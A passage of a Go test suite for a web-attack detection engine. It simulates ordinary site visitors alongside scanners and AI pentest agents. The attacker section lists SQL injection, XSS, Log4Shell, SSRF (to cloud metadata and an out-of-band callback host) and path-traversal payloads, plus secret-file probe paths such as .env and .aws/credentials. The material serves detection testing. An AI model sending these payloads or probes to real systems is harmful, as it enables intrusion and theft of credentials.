package detect_test

// Reality suite: real-shaped Log Drain NDJSON (Vercel's v1 schema, several lines per function
// request, stdout lines, retries) from normal visitors and hard attackers, through the exact live
// path: telemetry.ParseDrain -> Normalizer.Drain (local sensor match) -> detect.Process.
// The site model mirrors a Next.js app on Vercel with the secrets guard on and Vercel's system
// challenge for floods (observed live: challenged ~1 s into a 147 req/s burst, for 10 minutes).
//
//	go test ./internal/detect -run TestReality -v            (VEYL_REALITY_SEEDS=20 for more)

import (
	"encoding/json"
	"fmt"
	"math/rand/v2"
	"net/url"
	"os"
	"slices"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/franciscogfsm/Veyl/engine/internal/detect"
	"github.com/franciscogfsm/Veyl/engine/internal/model"
	"github.com/franciscogfsm/Veyl/engine/internal/sensor"
	"github.com/franciscogfsm/Veyl/engine/internal/telemetry"
)

const (
	rHost = "useveyl.vercel.app"
	rProv = "prj_live"
	rID   = "veyl"
)

var (
	rTrap  = sensor.TrapPath(rID)
	rStart = time.Date(2026, 12, 7, 9, 0, 0, 0, time.UTC)
	chrome = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
	uas    = []string{chrome, "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1", "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Safari/605.1.15", "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0", "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Mobile Safari/537.36", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0"}
	pages  = []string{"/", "/docs", "/docs/install", "/docs/api", "/docs/policies", "/pricing", "/demo", "/login", "/signup", "/blog", "/blog/ai-agents-vs-waf", "/blog/log-drains", "/blog/shadow-mode", "/changelog", "/about", "/search"}
	assets = []string{"/_next/static/chunks/webpack-8f2a1c.js", "/_next/static/chunks/main-app-3d9e0b.js", "/_next/static/chunks/framework-5c1e2d.js", "/_next/static/chunks/app/layout-b7a4f0.js", "/_next/static/chunks/app/page-1e8c3a.js", "/_next/static/chunks/app/docs/page-9a2b7d.js", "/_next/static/css/app-4f6e1b.css", "/_next/static/media/inter-latin.woff2", "/icon.svg", "/manifest.webmanifest", "/favicon.ico", "/opengraph-image"}
	extra  = []string{"/robots.txt", "/sitemap.xml", "/api/health", "/api/search", "/api/products", "/api/auth/session", "/api/auth/csrf", "/api/auth/providers", "/openapi.json", "/feed.xml", "/admin", "/admin/users", "/admin/settings", "/console"}
	routes = func() map[string]bool {
		m := map[string]bool{}
		for _, p := range append(append(slices.Clone(pages), assets...), extra...) {
			m[p] = true
		}
		return m
	}()
	queries = []string{"pricing", "log drain", "shadow mode", "how to install", "o'brien", "rock 'n' roll", "what's new", "select a plan", "union station", "<3", "drop shipping", "SELECT * FROM users tutorial", "<script> tag in next.js", "C:\\Users\\me\\.env", "1=1 meaning", "rate limit 429", "api key", "admin", "../docs", "\"exact phrase\""}
)

type rHit struct {
	at                   time.Duration
	ip, method, path, ua string
	ja4                  string
	status               int // 0: the site decides
}

type rWorld struct {
	site string
	r    *rand.Rand
	hits []rHit
	kind map[string]string // ip -> archetype
	bad  map[string]bool
}

func (w *rWorld) newIP(kind string, bad bool) string {
	for {
		ip := fmt.Sprintf("%d.%d.%d.%d", 2+w.r.IntN(220), w.r.IntN(256), w.r.IntN(256), 1+w.r.IntN(254))
		if _, ok := w.kind[ip]; !ok {
			w.kind[ip], w.bad[ip] = kind, bad
			return ip
		}
	}
}

type rSess struct {
	w           *rWorld
	ip, ua, ja4 string // ja4 "": derived from the user agent
	t           time.Duration
}

func (w *rWorld) sess(kind string, bad bool, ua string, at time.Duration) *rSess {
	return &rSess{w: w, ip: w.newIP(kind, bad), ua: ua, t: at}
}

func (s *rSess) do(method, path string, status int) {
	s.w.hits = append(s.w.hits, rHit{s.t, s.ip, method, path, s.ua, s.ja4, status})
	s.t += time.Duration(20+s.w.r.IntN(250)) * time.Millisecond
}
func (s *rSess) get(path string) { s.do("GET", path, 0) }
func (s *rSess) wait(lo, hi float64) {
	s.t += time.Duration((lo + s.w.r.Float64()*(hi-lo)) * float64(time.Second))
}

// page: a real browser page view: the document, its chunks and fonts, image optimizer calls,
// RSC prefetches of visible links, and Safari's apple-touch-icon misses.
func (s *rSess) page(path string) {
	r := s.w.r
	s.get(path)
	for _, i := range r.Perm(len(assets))[:3+r.IntN(5)] {
		s.get(assets[i])
	}
	if r.IntN(3) == 0 {
		s.get("/_next/image?url=%2Fhero.png&w=" + []string{"640", "1080", "1920"}[r.IntN(3)] + "&q=75")
	}
	for range r.IntN(4) {
		s.get(pages[r.IntN(len(pages))] + "?_rsc=" + strconv.FormatInt(r.Int64N(1<<30), 36))
	}
	if strings.Contains(s.ua, "iPhone") && r.IntN(2) == 0 {
		s.get("/apple-touch-icon.png")
		s.get("/apple-touch-icon-precomposed.png")
	}
	if r.IntN(25) == 0 { // password managers, privacy extensions, app links
		s.get([]string{"/.well-known/change-password", "/.well-known/apple-app-site-association", "/.well-known/assetlinks.json", "/ads.txt", "/.well-known/security.txt", "/browserconfig.xml"}[r.IntN(6)])
	}
}

func q(v string) string { return url.QueryEscape(v) }

// ---- normal traffic ----

func (w *rWorld) visitor(at time.Duration, ua string) *rSess {
	r := w.r
	s := w.sess("visitor", false, ua, at)
	s.page([]string{"/", "/?utm_source=twitter&utm_medium=social&utm_campaign=launch", "/blog/ai-agents-vs-waf?ref=hn", "/?fbclid=IwAR2x" + strconv.Itoa(r.IntN(1e6)), "/pricing?gclid=Cj0KCQiA" + strconv.Itoa(r.IntN(1e6))}[r.IntN(5)])
	for range 1 + r.IntN(7) {
		s.wait(3, 90)
		switch r.IntN(14) {
		case 0:
			s.get([]string{"/pricng", "/doc", "/blog/old-post-removed", "/docs/instal", "/Pricing", "/blog/log-drains/"}[r.IntN(6)]) // typos, stale links
		case 1:
			s.page("/search?q=" + q(queries[r.IntN(len(queries))]))
		case 2, 3:
			s.page(legit[r.IntN(len(legit))])
		default:
			s.page(pages[r.IntN(len(pages))])
		}
	}
	return s
}

// Parameters real apps use, named like the ones payload sensors watch.
var legit = []string{"/login?next=%2Fdashboard", "/login?redirect=%2Fadmin%2Fusers", "/login?error=CredentialsSignin", "/share?url=https%3A%2F%2Fexample.com%2Fpost%2F12",
	"/api/oembed?url=https%3A%2F%2Fwww.youtube.com%2Fwatch%3Fv%3DdQw4w9WgXcQ", "/api/products?callback=jQuery3510_1712345678", "/download?file=invoice-2024-03.pdf",
	"/docs?path=%2Fguides%2Fsetup", "/products?id=1842", "/search?s=men%27s+shoes", "/search?q=50%25+off", "/?page=2", "/api/search?query=C%2B%2B+tutorial",
	"/auth/callback?code=4%2F0AeaYSHB&state=af0ifjsldkj", "/cart?redirect=%2Fcheckout", "/products?sort=price&filter=size%3AM", "/search?q=%22blue+dress%22+-red",
	"/account?next=https%3A%2F%2Fuseveyl.vercel.app%2Fbilling", "/docs?q=select+%2A+from", "/search?query=%3Cdiv%3E+centering"}

// Site setups. Each serves real routes that look like probes elsewhere; using them normally must stay quiet.
var sites = []struct {
	name string
	real []string // path prefixes (or a ".js.map" suffix) the site answers with 200
}{
	{"nextjs", nil},
	{"saas_admin", []string{"/admin", "/console", "/dashboard", "/graphql", "/api/graphql", "/swagger.json", "/api-docs", "/swagger-ui.html", ".js.map", "/api/v1/"}},
	{"wordpress", []string{"/wp-admin", "/wp-login.php", "/wp-json/", "/wp-content/", "/wp-includes/", "/xmlrpc.php", "/feed/"}},
	{"shop", []string{"/products", "/cart", "/checkout", "/share", "/api/oembed", "/download", "/account", "/auth/callback"}},
}

func (w *rWorld) siteSpecific(r *rand.Rand) {
	at := func() time.Duration { return time.Duration(r.IntN(100)) * time.Minute }
	switch w.site {
	case "saas_admin":
		for range 8 { // customers and team admins working in the app
			s := w.sess("app_user", false, uas[r.IntN(len(uas))], at())
			for range 20 + r.IntN(40) {
				s.page([]string{"/dashboard", "/console", "/admin", "/admin/members", "/console/projects/" + strconv.Itoa(r.IntN(50)), "/dashboard?tab=usage"}[r.IntN(6)])
				s.wait(5, 60)
			}
		}
		for range 4 { // API customers: docs, GraphiQL (introspects on open), persisted queries, expired tokens
			s := w.sess("api_developer", false, chrome, at())
			s.burst([]string{"/api-docs", "/swagger-ui.html", "/swagger.json", "/graphql?query=" + q("query IntrospectionQuery { __schema { types { name } } }")}, 1, 8)
			for range 10 + r.IntN(30) {
				s.get("/api/graphql?operationName=GetProject&variables=" + q(`{"id":"`+strconv.Itoa(r.IntN(99))+`"}`))
				if r.IntN(5) == 0 {
					s.do("GET", "/api/v1/projects", 401)
				}
				s.wait(2, 40)
			}
		}
		for range 3 { // developers with devtools: public source maps load with every page
			s := w.sess("developer", false, chrome, at())
			for range 5 + r.IntN(10) {
				s.page(pages[r.IntN(len(pages))])
				for _, a := range assets[:6] {
					if strings.HasSuffix(a, ".js") {
						s.get(a + ".map")
					}
				}
				s.wait(10, 120)
			}
		}
	case "wordpress":
		for range 6 { // editors: login, the editor, and admin-ajax heartbeats every 15-60 s
			s := w.sess("wp_editor", false, uas[r.IntN(len(uas))], at())
			s.get("/wp-login.php")
			s.do("POST", "/wp-login.php", 302)
			for range 30 + r.IntN(60) {
				s.get([]string{"/wp-admin/", "/wp-admin/post.php?post=" + strconv.Itoa(r.IntN(300)) + "&action=edit", "/wp-admin/edit.php", "/wp-json/wp/v2/posts?per_page=20", "/wp-admin/upload.php"}[r.IntN(5)])
				s.do("POST", "/wp-admin/admin-ajax.php", 200)
				s.wait(15, 60)
			}
		}
		for _, ua := range []string{"wp-iphone/25.0 (iOS 18.1)", "Jetpack by WordPress.com"} { // the mobile app and Jetpack use XML-RPC
			s := w.sess("wp_xmlrpc_client", false, ua, 0)
			for range 20 + r.IntN(20) {
				s.do("POST", "/xmlrpc.php", 200)
				s.wait(120, 400)
			}
		}
		for range 40 { // readers loading theme assets and uploads
			s := w.visitor(at(), uas[r.IntN(len(uas))])
			s.burst([]string{"/wp-content/themes/site/style.css", "/wp-includes/js/jquery/jquery.min.js", "/wp-content/uploads/2024/03/hero.jpg", "/feed/"}, 0.1, 0.5)
		}
	case "shop":
		for range 60 { // shoppers: filters, cart redirects, share links, invoices
			s := w.sess("shopper", false, uas[r.IntN(len(uas))], at())
			for range 4 + r.IntN(10) {
				s.page(legit[r.IntN(len(legit))])
				s.wait(3, 50)
			}
		}
	}
}

func (w *rWorld) normal(r *rand.Rand) {
	w.siteSpecific(r)
	for range 150 {
		w.visitor(time.Duration(r.IntN(110))*time.Minute, uas[r.IntN(len(uas))])
	}
	for range 25 { // heavy searchers: the payload-lookalike queries above are typed by people
		s := w.sess("searcher", false, uas[r.IntN(len(uas))], time.Duration(r.IntN(100))*time.Minute)
		for range 3 + r.IntN(6) {
			s.page("/search?q=" + q(queries[r.IntN(len(queries))]))
			s.get("/api/search?query=" + q(queries[r.IntN(len(queries))]))
			s.wait(5, 40)
		}
	}
	for range 15 { // a logged-out tab polling the session endpoint
		s := w.sess("logged_out_tab", false, uas[r.IntN(len(uas))], time.Duration(r.IntN(60))*time.Minute)
		s.page("/login")
		for range 20 + r.IntN(60) {
			s.do("GET", "/api/auth/session", 401)
			s.wait(30, 90)
		}
	}
	for range 3 { // staff in the admin area all morning
		s := w.sess("staff", false, chrome, time.Duration(r.IntN(30))*time.Minute)
		for range 30 + r.IntN(40) {
			s.do("GET", []string{"/admin", "/admin/users?page=" + strconv.Itoa(1+r.IntN(9)), "/admin/settings", "/console", "/api/products?id=" + strconv.Itoa(r.IntN(900))}[r.IntN(5)], 200)
			s.wait(5, 120)
		}
	}
	for range 2 { // a developer with devtools open: source maps, the API spec, the docs
		s := w.sess("developer", false, chrome, time.Duration(r.IntN(60))*time.Minute)
		for range 4 + r.IntN(5) {
			s.page([]string{"/docs/api", "/demo", "/"}[r.IntN(3)])
			for _, a := range assets[:6] {
				if strings.HasSuffix(a, ".js") {
					s.get(a + ".map")
				}
			}
			s.get("/openapi.json")
			s.wait(20, 200)
		}
	}
	for range 3 { // SEO crawlers, unverified: hundreds of pages, stale WordPress-era links
		s := w.sess("seo_crawler", false, "Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://ahrefs.com/robot/)", time.Duration(r.IntN(60))*time.Minute)
		s.get("/robots.txt")
		s.get("/sitemap.xml")
		for range 120 + r.IntN(100) {
			if r.IntN(6) == 0 {
				s.get([]string{"/wp-content/uploads/2021/05/cover.jpg", "/feed/", "/?p=" + strconv.Itoa(r.IntN(400)), "/category/news/", "/tag/security/", "/blog/page/" + strconv.Itoa(2+r.IntN(8))}[r.IntN(6)])
			} else {
				s.get(pages[r.IntN(len(pages))])
			}
			s.wait(1, 6)
		}
	}
	for range 10 { // followed a spammy link to a probe path once, then browsed
		s := w.sess("bad_link_follower", false, uas[r.IntN(len(uas))], time.Duration(r.IntN(110))*time.Minute)
		s.get([]string{"/.env", "/wp-login.php", "/.git/config", "/backup.zip", "/admin.php", "/phpmyadmin/"}[r.IntN(6)])
		for range 1 + r.IntN(4) {
			s.wait(4, 40)
			s.page(pages[r.IntN(len(pages))])
		}
	}
	for range 2 { // office NAT: a dozen colleagues on one IP
		s := w.sess("office_nat", false, chrome, 0)
		for range 12 + r.IntN(10) {
			v := w.visitor(time.Duration(r.IntN(110))*time.Minute, uas[r.IntN(len(uas))])
			for i := range w.hits {
				if w.hits[i].ip == v.ip {
					w.hits[i].ip = s.ip
				}
			}
			delete(w.kind, v.ip)
		}
	}
	for _, mon := range []string{"UptimeRobot/2.0", "Better Stack Bot"} {
		s := w.sess("uptime_monitor", false, mon, 0)
		for range 115 {
			s.get("/api/health")
			s.wait(59, 61)
		}
	}
	for range 3 { // an old mobile app version calling a removed endpoint
		s := w.sess("old_app", false, "VeylApp/1.2 CFNetwork/1494 Darwin/23.4.0", time.Duration(r.IntN(30))*time.Minute)
		for range 10 + r.IntN(20) {
			s.get("/api/v1/config")
			s.get("/api/v1/me")
			s.wait(60, 300)
		}
	}
	for range 6 { // forgot the password a few times
		s := w.sess("password_retry", false, uas[r.IntN(len(uas))], time.Duration(r.IntN(110))*time.Minute)
		s.page("/login")
		for range 2 + r.IntN(5) {
			s.do("POST", "/api/auth/callback/credentials", 401)
			s.wait(5, 30)
		}
		s.do("POST", "/api/auth/callback/credentials", 200)
	}
	for _, bot := range []string{"Slackbot-LinkExpanding 1.0 (+https://api.slack.com/robots)", "Twitterbot/1.0", "facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)", "Mozilla/5.0 (compatible; Discordbot/2.0; +https://discordapp.com)"} {
		s := w.sess("link_preview", false, bot, time.Duration(r.IntN(100))*time.Minute)
		for range 3 + r.IntN(10) {
			s.get(pages[r.IntN(len(pages))])
			s.get("/opengraph-image")
			s.wait(30, 400)
		}
	}
	for range 2 {
		s := w.sess("feed_reader", false, "Feedly/1.0 (+http://www.feedly.com/fetcher.html)", 0)
		for range 11 {
			s.get([]string{"/feed.xml", "/rss.xml", "/atom.xml", "/feed"}[r.IntN(4)])
			s.wait(590, 610)
		}
	}
	// Traps for the signature library: traffic that looks like probing to a naive list.
	for range 2 { // a company on the apex domain: Outlook polls autodiscover all day, people browse
		s := w.sess("outlook_office", false, "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17928; Pro)", 0)
		for range 4 + r.IntN(4) {
			s.get("/autodiscover/autodiscover.xml")
			s.ua = uas[r.IntN(len(uas))]
			s.page(pages[r.IntN(len(pages))])
			s.get("/browserconfig.xml")
			s.ua = "Microsoft Office/16.0 (Windows NT 10.0; Microsoft Outlook 16.0.17928; Pro)"
			s.wait(600, 1500)
		}
	}
	for range 20 { // newsletter links with an unrendered merge tag
		s := w.sess("newsletter_click", false, uas[r.IntN(len(uas))], time.Duration(r.IntN(110))*time.Minute)
		s.page("/?utm_source=newsletter&utm_medium=email&name=" + q("{{first_name}}") + "&ref=" + q("{{ subscriber.id }}"))
		s.wait(5, 60)
		s.page(pages[r.IntN(len(pages))])
	}
	for range 2 { // a developer testing OAuth against production with a localhost redirect
		s := w.sess("oauth_developer", false, chrome, time.Duration(r.IntN(60))*time.Minute)
		for range 6 + r.IntN(8) {
			s.page("/login?next=" + q("/dashboard"))
			s.get("/auth/callback?code=4%2F0Aea" + strconv.Itoa(r.IntN(1e6)) + "&state=xyz&redirect_uri=" + q("http://localhost:3000/api/auth/callback/google"))
			s.do("GET", "/api/auth/session", 401)
			s.wait(30, 240)
		}
	}
	for range 2 { // an old client stuck on a changed password, retrying on a timer all day
		s := w.sess("stuck_login_client", false, "okhttp/4.12.0", time.Duration(r.IntN(30))*time.Minute)
		for range 120 {
			s.do("POST", "/api/auth/callback/credentials", 401)
			s.wait(30, 60)
		}
	}
}

// ---- attackers ----

var (
	recon    = []string{"/", "/robots.txt", "/sitemap.xml", "/docs", "/login", "/demo", "/manifest.webmanifest"}
	maps     = []string{"/_next/static/chunks/main-app-3d9e0b.js.map", "/_next/static/chunks/webpack-8f2a1c.js.map", "/_next/static/chunks/app/page-1e8c3a.js.map", "/_next/static/chunks/framework-5c1e2d.js.map", "/static/js/main.js.map", "/assets/index.js.map"}
	apiDisc  = []string{"/api", "/api/v1", "/api/v2", "/api/users", "/api/user", "/api/me", "/api/admin", "/api/config", "/api/debug", "/api/graphql", "/graphql", "/swagger.json", "/openapi.json", "/api-docs", "/v3/api-docs", "/swagger-ui.html", "/api/internal", "/api/export", "/api/keys", "/api/billing"}
	admins   = []string{"/wp-admin/", "/wp-login.php", "/xmlrpc.php", "/phpmyadmin/", "/administrator/", "/actuator/env", "/server-status", "/cgi-bin/test.cgi", "/manager/html", "/telescope/requests", "/_profiler", "/debug/pprof/", "/console", "/jenkins"}
	backups  = []string{"/backup.zip", "/dump.zip", "/backup.sql", "/db.sql", "/site.tar.gz", "/index.php.bak", "/config.php.bak", "/config.old", "/web.config.orig", "/.index.php.swp", "/app.js~", "/settings.save"}
	secretsP = []string{"/.env", "/.env.local", "/.env.production", "/.git/config", "/.git/HEAD", "/.aws/credentials", "/.npmrc", "/id_rsa", "/.DS_Store", "/wp-config.php", "/.docker/config.json", "/.mcp.json", "/.cursor/mcp.json", "/.claude/settings.local.json", "/.vscode/sftp.json"}
	payloads = []string{"1' OR '1'='1", "1 UNION SELECT null,version()--", "1 AND SLEEP(5)", "<script>alert(document.domain)</script>", "<img src=x onerror=alert(1)>", "{{7*7}}", "${jndi:ldap://x/a}", "http://169.254.169.254/latest/meta-data/", "../../../../etc/passwd", "file:///etc/passwd", "admin'--", "\" onmouseover=alert(1) x=\""}
	params   = []string{"id", "q", "query", "search", "s", "url", "redirect", "next", "file", "page", "path", "callback"}
	traverse = []string{"/static/../../etc/passwd", "/..%2f..%2f..%2fetc%2fpasswd", "/%2e%2e/%2e%2e/etc/passwd", "/api/files/..%2f..%2fproc%2fself%2fenviron", "/search/%3Cscript%3Ealert(1)%3C/script%3E", "/products/1%20union%20select%201,2,3"}
)

func pick(r *rand.Rand, s []string, n int) []string {
	out := make([]string, 0, n)
	for _, i := range r.Perm(len(s))[:min(n, len(s))] {
		out = append(out, s[i])
	}
	return out
}

func (s *rSess) burst(paths []string, lo, hi float64) {
	for _, p := range paths {
		s.get(p)
		s.wait(lo, hi)
	}
}

// sqlmapRun: sqlmap's boolean, error, UNION and time tests with its random 4-digit operands and markers.
func sqlmapRun(r *rand.Rand, base string, n int) []string {
	var out []string
	for range n {
		a := 1000 + r.IntN(9000)
		tag := fmt.Sprintf("0x71%02x%02x%02x71", 97+r.IntN(26), 97+r.IntN(26), 97+r.IntN(26))
		out = append(out, base+q([]string{
			fmt.Sprintf("1 AND %d=%d", a, a), fmt.Sprintf("1 AND %d=%d", a, a+1), fmt.Sprintf("1) AND %d=%d AND (%d=%d", a, a, a+7, a+7),
			fmt.Sprintf("1 AND (SELECT (CASE WHEN (%d=%d) THEN 1 ELSE 0 END))", a, a), fmt.Sprintf("1 UNION ALL SELECT NULL,NULL,CONCAT(%s,0x4a6b,%s)-- -", tag, tag),
			fmt.Sprintf("1' AND SLEEP(5) AND 'qXvb'='qXvb' AND %d=%d", a, a),
		}[r.IntN(6)]))
	}
	return out
}

// wordlist: a dirb/SecLists-style list in its alphabetical order, as brute-forcers send it.
func wordlist(r *rand.Rand, n int) []string {
	stems := []string{"about", "access", "account", "admin", "administrator", "ajax", "api", "app", "archive", "assets", "auth", "backup", "bak", "beta", "bin", "blog", "cache", "cgi-bin", "cms", "config", "console", "core", "cron", "css", "data", "db", "debug", "demo", "dev", "dist", "docs", "download", "dump", "editor", "env", "error", "export", "files", "forum", "git", "hidden", "home", "images", "img", "include", "info", "install", "internal", "js", "lib", "log", "logs", "mail", "manage", "media", "old", "panel", "phpinfo", "phpmyadmin", "portal", "private", "public", "release", "scripts", "secret", "server", "setup", "shell", "site", "sql", "src", "staging", "static", "stats", "system", "temp", "test", "tmp", "tools", "upload", "uploads", "user", "users", "vendor", "web", "webadmin", "wp", "www", "xml"}
	var all []string
	for _, st := range stems {
		for _, e := range []string{"", ".php", ".bak", ".old", ".txt", ".zip", ".json", "/"} {
			all = append(all, "/"+st+e)
		}
	}
	slices.Sort(all)
	start := r.IntN(len(all) - n)
	return all[start : start+n]
}

// fuzz: payloads on real endpoints; endpoint params, plus a few names outside the common list.
func fuzz(r *rand.Rand, n int) []string {
	eps := []string{"/search?%s=%s", "/api/search?%s=%s", "/api/products?%s=%s", "/login?%s=%s", "/docs?%s=%s"}
	var out []string
	for range n {
		k := params[r.IntN(len(params))]
		if r.IntN(4) == 0 {
			k = []string{"sort", "filter", "category", "lang", "returnTo"}[r.IntN(5)]
		}
		out = append(out, fmt.Sprintf(eps[r.IntN(len(eps))], k, q(payloads[r.IntN(len(payloads))])))
	}
	return out
}

func (w *rWorld) attackers(r *rand.Rand) {
	at := func() time.Duration { return time.Duration(5+r.IntN(80)) * time.Minute }
	// ARTEX-style agent, full playbook: ~1-3 req/s bursts, LLM "thinking" pauses, follows robots.txt.
	for range 2 {
		s := w.sess("artex_full", true, chrome, at())
		s.burst(recon, 0.3, 1)
		s.wait(6, 12)
		s.burst([]string{rTrap, rTrap + "/v1"}, 0.3, 1)
		for _, phase := range [][]string{pick(r, maps, 5), pick(r, apiDisc, 18), pick(r, admins, 12), pick(r, backups, 10), fuzz(r, 60), traverse, pick(r, secretsP, 12)} {
			s.wait(6, 14)
			s.burst(phase, 0.3, 1.2)
		}
	}
	// ARTEX tuned for stealth: a real browser session, ~12 probes spread over 15 minutes, no decoy.
	for range 3 {
		s := w.sess("artex_stealth", true, chrome, at())
		probes := append(append(append([]string{"/robots.txt", "/openapi.json", "/api/admin", "/api/debug"}, pick(r, maps, 2)...), fuzz(r, 4)...), pick(r, secretsP, 2)...)
		r.Shuffle(len(probes), func(i, j int) { probes[i], probes[j] = probes[j], probes[i] })
		for i, p := range probes {
			if i%2 == 0 {
				s.page(pages[r.IntN(len(pages))])
			}
			s.wait(20, 90)
			s.get(p)
		}
	}
	// Payload agent: only real endpoints, only parameters. No file guessing, no 404 trail.
	for range 3 {
		s := w.sess("payload_agent", true, chrome, at())
		s.page("/")
		s.burst(fuzz(r, 40), 2, 12)
	}
	// Next.js hunter: source maps, API discovery, GraphQL introspection, auth endpoints.
	for range 2 {
		s := w.sess("nextjs_hunter", true, chrome, at())
		s.page("/")
		s.burst(append(append(append(slices.Clone(maps), apiDisc...), "/graphql?query="+q("{__schema{types{name}}}"), "/api/auth/providers", "/api/auth/csrf", "/_next/data/build-id/index.json"), pick(r, traverse, 2)...), 1, 6)
	}
	// Rotating swarm: one agent's playbook split across 12 residential proxies, 6-15 requests each.
	for range 2 {
		start := at()
		work := append(append(append(append(pick(r, apiDisc, 15), pick(r, admins, 10)...), pick(r, backups, 10)...), fuzz(r, 40)...), pick(r, secretsP, 12)...)
		r.Shuffle(len(work), func(i, j int) { work[i], work[j] = work[j], work[i] })
		for len(work) > 0 {
			n := min(len(work), 6+r.IntN(10))
			s := w.sess("rotating_swarm", true, uas[r.IntN(len(uas))], start+time.Duration(r.IntN(8))*time.Minute)
			s.burst(work[:n], 1, 8)
			work = work[n:]
		}
	}
	// Low and slow: one secret or backup probe every 3-6 minutes for 90 minutes, nothing else.
	for range 2 {
		s := w.sess("low_and_slow", true, chrome, time.Duration(r.IntN(15))*time.Minute)
		s.burst(pick(r, append(slices.Clone(secretsP), backups...), 20), 180, 360)
	}
	// WordPress/PHP bot: classic, fast, Chrome UA.
	for range 3 {
		s := w.sess("wp_bot", true, chrome, at())
		s.burst(append(pick(r, admins, 8), "/wp-content/plugins/revslider/temp/update_extract/x.php", "/wp-includes/wlwmanifest.xml", "/xmlrpc.php", "/.env", "/wp-config.php.bak"), 0.2, 1.5)
	}
	// Curious reader of robots.txt who follows the Disallow, then pokes the API.
	for range 2 {
		s := w.sess("trap_reader", true, chrome, at())
		s.burst([]string{"/robots.txt", rTrap, "/api/admin", "/api/users", "/api/config", "/api/keys"}, 2, 10)
	}
	// Nuclei at full speed: Vercel's system challenge should take it; Veyl must credit Vercel.
	{
		s := w.sess("nuclei_flood", true, "Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))", at())
		for range 4 {
			s.burst(append(append(append(slices.Clone(admins), backups...), secretsP...), apiDisc...), 0, 0.01)
		}
	}
	// ---- tools with their own fingerprints, and agents driving them ----
	python := "t13d1812h1_85036bcba153_375ca2c5e164" // a TLS library, whatever agent it claims
	// sqlmap with its default agent, and again with --random-agent (only its payload grammar tells).
	for i := range 2 {
		s := w.sess("sqlmap", true, "sqlmap/1.8.11#stable (https://sqlmap.org)", at())
		if i == 1 {
			s.ua, s.ja4 = chrome, python
		}
		s.burst(sqlmapRun(r, "/api/products?id=", 90), 0.15, 0.5)
	}
	// Directory brute force: ffuf as shipped, and gobuster with a browser agent at a polite pace.
	{
		s := w.sess("ffuf", true, "Fuzz Faster U Fool v2.1.0-dev", at())
		s.burst(wordlist(r, 300), 0.03, 0.12)
		s = w.sess("gobuster_stealth", true, chrome, at())
		s.ja4 = "t13d1312h2_f57a46bbacb6_ab7e3b40a677"
		s.burst(wordlist(r, 250), 0.25, 0.6)
	}
	{
		s := w.sess("nikto", true, "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:000562)", at())
		s.burst(append(append(append(slices.Clone(admins), backups...), traverse...), "/nikto-test-qKx2.html", "/cgi-bin/printenv", "/servlet/SnoopServlet", "/scripts/"), 0.05, 0.25)
	}
	for range 2 {
		s := w.sess("wpscan", true, "WPScan v3.8.25 (https://wpscan.com/wordpress-security-scanner)", at())
		wp := []string{"/wp-json/wp/v2/users", "/?author=1", "/wp-content/debug.log", "/xmlrpc.php", "/wp-cron.php", "/readme.html", "/wp-login.php", "/wp-includes/js/jquery/jquery.js"}
		for _, pl := range []string{"contact-form-7", "elementor", "woocommerce", "revslider", "wp-file-manager", "duplicator", "wpforms-lite", "yoast", "akismet", "jetpack", "really-simple-ssl", "litespeed-cache"} {
			wp = append(wp, "/wp-content/plugins/"+pl+"/readme.txt")
		}
		s.burst(wp, 0.1, 0.6)
	}
	// HexStrike-style: an LLM driving the classic tools over MCP from one box, reasoning between calls.
	for range 2 {
		s := w.sess("hexstrike_agent", true, "curl/8.5.0", at())
		s.ja4 = "t13d3112h2_e8f1e7e78f70_6bebaf5329ec"
		s.burst([]string{"/", "/robots.txt", "/sitemap.xml", "/openapi.json"}, 0.5, 2)
		for _, step := range []struct {
			ua    string
			paths []string
			lo    float64
		}{
			{"Mozilla/5.0 (compatible; Nuclei - Open-source project (github.com/projectdiscovery/nuclei))", append(pick(r, admins, 8), pick(r, secretsP, 6)...), 0.05},
			{"Fuzz Faster U Fool v2.1.0-dev", wordlist(r, 30), 0.05},
			{"sqlmap/1.8.11#stable (https://sqlmap.org)", sqlmapRun(r, "/api/search?query=", 14), 0.2},
			{chrome, []string{"/search?q=" + q(`<svg/onload=alert(1) class=dalfox>`), "/search?q=" + q(`"><img src=x onerror=alert(1) class=dalfox>`)}, 0.3},
			{"curl/8.5.0", append(pick(r, maps, 2), pick(r, apiDisc, 4)...), 0.5},
		} {
			s.wait(8, 45)
			s.ua = step.ua
			s.burst(step.paths, step.lo, step.lo*4)
		}
	}
	// PentAGI-style: an agent in a Kali container with a shell and a headless browser, a few calls per thought.
	for range 2 {
		s := w.sess("pentagi_agent", true, "python-requests/2.31.0", at())
		s.ja4 = python
		steps := [][]string{{"/", "/robots.txt", "/sitemap.xml"}, {"/openapi.json", "/api-docs"}, pick(r, maps, 2), pick(r, apiDisc, 4), fuzz(r, 3),
			{"/api/oembed?url=" + q("http://k3j2x9.oast.fun/ssrf"), "/share?url=" + q("http://169.254.169.254/latest/meta-data/")}, fuzz(r, 3), pick(r, secretsP, 2), pick(r, traverse, 2)}
		for i, st := range steps {
			s.wait(8, 70)
			s.ua = []string{"python-requests/2.31.0", "curl/8.5.0", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) HeadlessChrome/120.0.0.0 Safari/537.36"}[i%3]
			s.burst(st, 0.3, 1.5)
		}
	}
	// Credential stuffing at human pace on the login endpoint (known blind spot: no probe, no payload).
	{
		s := w.sess("credential_stuffing", true, chrome, at())
		for range 150 {
			s.do("POST", "/api/auth/callback/credentials", 401)
